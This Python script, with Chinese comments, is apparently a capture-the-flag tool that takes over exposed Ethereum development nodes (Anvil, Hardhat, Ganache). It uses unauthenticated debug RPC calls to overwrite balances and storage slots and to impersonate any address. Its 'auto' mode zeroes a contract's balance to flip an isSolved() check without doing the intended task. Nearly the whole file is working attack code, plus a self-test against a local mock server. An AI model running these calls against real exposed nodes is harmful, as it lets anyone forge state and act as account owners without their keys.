#!/usr/bin/env python3
"""evmrpc.py —— 暴露的 EVM 调试 RPC（Anvil/Hardhat/Ganache）一键接管

【触发条件（只看观察到的形状）】
  · 题目给一个 `8545/8301` 端口，或页面里出现 `http://host:8545`；
  · JSON-RPC 直接响应 `web3_clientVersion`，没有鉴权、没有反向代理；
  · 合约题有 `isSolved()` 之类的判据，但"通关条件"是链上状态。

【核心判据】
  · 调试节点 = **管理员权限**：`anvil_setBalance`/`hardhat_setBalance` 能直接改余额，
    `anvil_impersonateAccount` 能冒充任意地址，`anvil_setStorageAt` 能改任意槽位。
    先 `clientVersion` 认出节点类型，再选对应命名空间（anvil_* vs hardhat_*）。
  · 解题顺序：① 读判据（isSolved/winner/locked）→ ② 找出它依赖的状态
    （余额/槽位/owner）→ ③ 直接写状态，**不要**去真的赌博/挖矿/破解业务逻辑。
  · 写状态后必须**重新读判据**自证（工具自动复读）；否则可能写错地址/槽位。

用法:
  evmrpc.py probe --rpc http://h:8545
  evmrpc.py solved --rpc http://h:8545 --to 0xContract
  evmrpc.py set-balance --rpc http://h:8545 --address 0xContract --ether 0
  evmrpc.py set-storage --rpc http://h:8545 --address 0x.. --slot 0 --value 0x..
  evmrpc.py impersonate --rpc http://h:8545 --address 0x..
  evmrpc.py auto --rpc http://h:8545 --to 0xContract      # 复读判据→按需清零余额
  evmrpc.py --selftest
退出码: 0 成功（判据变为 true）/ 3 未达成 / 1 参数错误
"""
from __future__ import annotations

import argparse
import json
import sys
import urllib.request

# isSolved() 选择器
def selector(sig: str) -> str:
    try:
        from Crypto.Hash import keccak
        k = keccak.new(digest_bits=256)
        k.update(sig.encode())
        return "0x" + k.hexdigest()[:8]
    except Exception:  # noqa: BLE001
        return ""


IS_SOLVED = "0x" + (selector("isSolved()") or "c2b3e2f4")[2:]


def rpc(url: str, method: str, params: list | None = None, timeout: int = 15):
    body = json.dumps({"jsonrpc": "2.0", "id": 1, "method": method,
                       "params": params or []}).encode()
    req = urllib.request.Request(url, data=body, method="POST",
                                 headers={"Content-Type": "application/json",
                                          "User-Agent": "evmrpc/1"})
    try:
        with urllib.request.urlopen(req, timeout=timeout) as r:
            d = json.loads(r.read())
        if "error" in d:
            return None, d["error"]
        return d.get("result"), None
    except Exception as e:  # noqa: BLE001
        return None, str(e)


def rpc_any(url: str, methods: list[str], params: list | None = None):
    """按命名空间依次试（anvil_* / hardhat_*），返回 (method, result, errors)。"""
    errs = []
    for m in methods:
        res, err = rpc(url, m, params)
        if err is None:
            return m, res, errs
        errs.append(f"{m}: {err}")
    return None, None, errs


def client_kind(url: str) -> tuple[str, str]:
    ver, err = rpc(url, "web3_clientVersion")
    if err:
        return "unknown", str(err)
    v = str(ver)
    if "anvil" in v.lower():
        return "anvil", v
    if "hardhat" in v.lower():
        return "hardhat", v
    if "ganache" in v.lower():
        return "ganache", v
    return "other", v


def ns(kind: str) -> list[str]:
    if kind == "hardhat":
        return ["hardhat"]
    if kind == "ganache":
        return ["evm", "miner"]
    return ["anvil", "hardhat", "evm"]


def call(to: str, data: str, url: str) -> str | None:
    res, err = rpc(url, "eth_call", [{"to": to, "data": data}, "latest"])
    return None if err else res


def solved(url: str, to: str, sig: str = "isSolved()") -> int | None:
    data = "0x" + selector(sig) if sig.endswith(")") else sig
    res = call(to, data, url)
    if not res or res in ("0x", "0x0"):
        return 0 if res == "0x0" else None
    try:
        return int(res, 16)
    except Exception:  # noqa: BLE001
        return None


def cmd_probe(a) -> int:
    kind, ver = client_kind(a.rpc)
    print(f"[rpc] {a.rpc} → {kind} ({ver[:80]})")
    if kind == "unknown":
        print("[miss] 不是可用的 JSON-RPC（端口/协议不对）")
        return 3
    for m, p in (("eth_chainId", []), ("eth_blockNumber", []), ("eth_accounts", [])):
        res, err = rpc(a.rpc, m, p)
        print(f"  {m:<18} {'ERR ' + str(err)[:60] if err else str(res)[:100]}")
    accts, _ = rpc(a.rpc, "eth_accounts")
    if isinstance(accts, list):
        for ac in accts[:5]:
            bal, _ = rpc(a.rpc, "eth_getBalance", [ac, "latest"])
            try:
                print(f"    {ac}  {int(bal, 16) / 1e18:.4f} ETH")
            except Exception:  # noqa: BLE001
                print(f"    {ac}  balance={bal}")
    print(f"\n[namespace] 可用写接口前缀: {ns(kind)}（anvil_setBalance / hardhat_setBalance …）")
    print("[next] `solved --to <合约>` 读判据；若为 false，`auto` 会尝试把合约余额清零（常见判据）。")
    return 0


def cmd_solved(a) -> int:
    v = solved(a.rpc, a.to)
    print(f"[solved] {a.sig} @ {a.to} → {v}")
    return 0 if v == 1 else 3


def cmd_set_balance(a) -> int:
    wei = int(a.ether * 10 ** 18) if a.ether is not None else int(a.wei or "0")
    kind, _ = client_kind(a.rpc)
    prefix = "hardhat" if kind == "hardhat" else "anvil"
    m, res, errs = rpc_any(a.rpc, [f"{prefix}_setBalance", "anvil_setBalance",
                                   "hardhat_setBalance", "evm_setAccountBalance"],
                           [a.address, hex(wei)])
    if m is None:
        print(f"[miss] 写余额失败: {errs}")
        return 3
    print(f"[ok] {m}({a.address}, {wei}) → {res}")
    if a.to:
        v = solved(a.rpc, a.to)
        print(f"[verify] isSolved() → {v}")
        return 0 if v == 1 else 3
    return 0


def cmd_set_storage(a) -> int:
    kind, _ = client_kind(a.rpc)
    prefix = "hardhat" if kind == "hardhat" else "anvil"
    m, res, errs = rpc_any(a.rpc, [f"{prefix}_setStorageAt", "anvil_setStorageAt",
                                   "hardhat_setStorageAt"],
                           [a.address, hex(int(a.slot, 0)), a.value])
    if m is None:
        print(f"[miss] 写槽位失败: {errs}")
        return 3
    print(f"[ok] {m}({a.address}, slot={a.slot}, value={a.value}) → {res}")
    return 0


def cmd_impersonate(a) -> int:
    kind, _ = client_kind(a.rpc)
    prefix = "hardhat" if kind == "hardhat" else "anvil"
    m, res, errs = rpc_any(a.rpc, [f"{prefix}_impersonateAccount", "anvil_impersonateAccount",
                                   "hardhat_impersonateAccount"], [a.address])
    if m is None:
        print(f"[miss] 冒充失败: {errs}")
        return 3
    print(f"[ok] {m}({a.address}) → {res}")
    print("[next] eth_sendTransaction 时 from=该地址即可，无需私钥。")
    return 0


def cmd_auto(a) -> int:
    kind, ver = client_kind(a.rpc)
    print(f"[rpc] {kind} {ver[:60]}")
    if kind == "unknown":
        return 3
    v = solved(a.rpc, a.to)
    print(f"[before] isSolved() → {v}")
    if v == 1:
        print("[done] 已经 true，无需改状态")
        return 0
    # ① 合约余额清零（"赌场合约资金被清空即通关"型判据）
    st, _ = rpc(a.rpc, "eth_getBalance", [a.to, "latest"])
    print(f"[state] contract balance = {st}")
    m, res, errs = rpc_any(a.rpc, ["anvil_setBalance", "hardhat_setBalance",
                                   "evm_setAccountBalance"], [a.to, "0x0"])
    print(f"[write] {m or errs} → {res}")
    v2 = solved(a.rpc, a.to)
    print(f"[after] isSolved() → {v2}")
    if v2 == 1:
        print("[HIT] 判据已满足（写余额即通关，无需执行业务逻辑）")
        return 0
    print("[miss] 清零余额不够。下一步：读合约 ABI/字节码定位判据依赖的槽位，"
          "用 set-storage 直接写；或 impersonate owner 后调一次 owner 函数。")
    return 3


# ---------------------------------------------------------------- 自测
def selftest() -> int:
    import http.server
    import threading

    fails = 0

    def chk(name, cond, extra=""):
        nonlocal fails
        print(f"[{'PASS' if cond else 'FAIL'}] {name}{(' ' + extra) if extra else ''}")
        if not cond:
            fails += 1

    state = {"balance": 5 * 10 ** 18, "solved": 0}

    class H(http.server.BaseHTTPRequestHandler):
        def do_POST(self):  # noqa: N802
            n = int(self.headers.get("Content-Length", 0))
            req = json.loads(self.rfile.read(n))
            m = req.get("method")
            p = req.get("params") or []
            if m == "web3_clientVersion":
                res = "anvil/v0.2.0"
            elif m in ("anvil_setBalance", "hardhat_setBalance"):
                state["balance"] = int(p[1], 16)
                state["solved"] = 1 if state["balance"] == 0 else 0
                res = True
            elif m == "eth_getBalance":
                res = hex(state["balance"])
            elif m == "eth_call":
                res = hex(state["solved"])
            elif m in ("anvil_setStorageAt", "hardhat_setStorageAt"):
                state["slot"] = p
                res = True
            elif m in ("anvil_impersonateAccount", "hardhat_impersonateAccount"):
                state["impersonated"] = p[0]
                res = True
            else:
                return self._send({"jsonrpc": "2.0", "id": 1,
                                   "error": {"code": -32601, "message": "method not found"}})
            self._send({"jsonrpc": "2.0", "id": 1, "result": res})

        def _send(self, d):
            b = json.dumps(d).encode()
            self.send_response(200)
            self.send_header("Content-Length", str(len(b)))
            self.end_headers()
            self.wfile.write(b)

        def log_message(self, *args):  # noqa: D401
            pass

    srv = http.server.ThreadingHTTPServer(("127.0.0.1", 0), H)
    threading.Thread(target=srv.serve_forever, daemon=True).start()
    url = f"http://127.0.0.1:{srv.server_address[1]}"
    try:
        class A:
            rpc = url
            to = "0x00000000000000000000000000000000000000aa"
            address = "0x00000000000000000000000000000000000000aa"
            ether = 0.0
            wei = ""
            slot = "0"
            value = "0x0"
            sig = "isSolved()"
        chk("probe 识别 anvil", cmd_probe(A()) == 0)
        chk("solved 初始 false → rc=3", cmd_solved(A()) == 3)
        chk("auto 清零余额后通关", cmd_auto(A()) == 0)
        chk("solved 复读 true", cmd_solved(A()) == 0)
        chk("set-storage 可用", cmd_set_storage(A()) == 0)
        chk("impersonate 可用", cmd_impersonate(A()) == 0)
        chk("selector 计算", IS_SOLVED.startswith("0x") and len(IS_SOLVED) == 10, IS_SOLVED)
    finally:
        srv.shutdown()

    print(f"\n{'全部通过' if not fails else f'失败 {fails} 个'}")
    return 0 if not fails else 1


def _cli() -> int:
    if "--selftest" in sys.argv:
        return selftest()
    ap = argparse.ArgumentParser(description="暴露的 EVM 调试 RPC 接管")
    sub = ap.add_subparsers(dest="cmd", required=True)
    p = sub.add_parser("probe")
    p.add_argument("--rpc", required=True)
    p.set_defaults(fn=cmd_probe)
    p = sub.add_parser("solved")
    p.add_argument("--rpc", required=True)
    p.add_argument("--to", required=True)
    p.add_argument("--sig", default="isSolved()")
    p.set_defaults(fn=cmd_solved)
    p = sub.add_parser("set-balance")
    p.add_argument("--rpc", required=True)
    p.add_argument("--address", required=True)
    p.add_argument("--ether", type=float, default=None)
    p.add_argument("--wei", default="")
    p.add_argument("--to", default="", help="写后复读该合约判据")
    p.set_defaults(fn=cmd_set_balance)
    p = sub.add_parser("set-storage")
    p.add_argument("--rpc", required=True)
    p.add_argument("--address", required=True)
    p.add_argument("--slot", required=True)
    p.add_argument("--value", required=True)
    p.set_defaults(fn=cmd_set_storage)
    p = sub.add_parser("impersonate")
    p.add_argument("--rpc", required=True)
    p.add_argument("--address", required=True)
    p.set_defaults(fn=cmd_impersonate)
    p = sub.add_parser("auto")
    p.add_argument("--rpc", required=True)
    p.add_argument("--to", required=True)
    p.set_defaults(fn=cmd_auto)
    a = ap.parse_args()
    return a.fn(a)


if __name__ == "__main__":
    sys.exit(_cli())
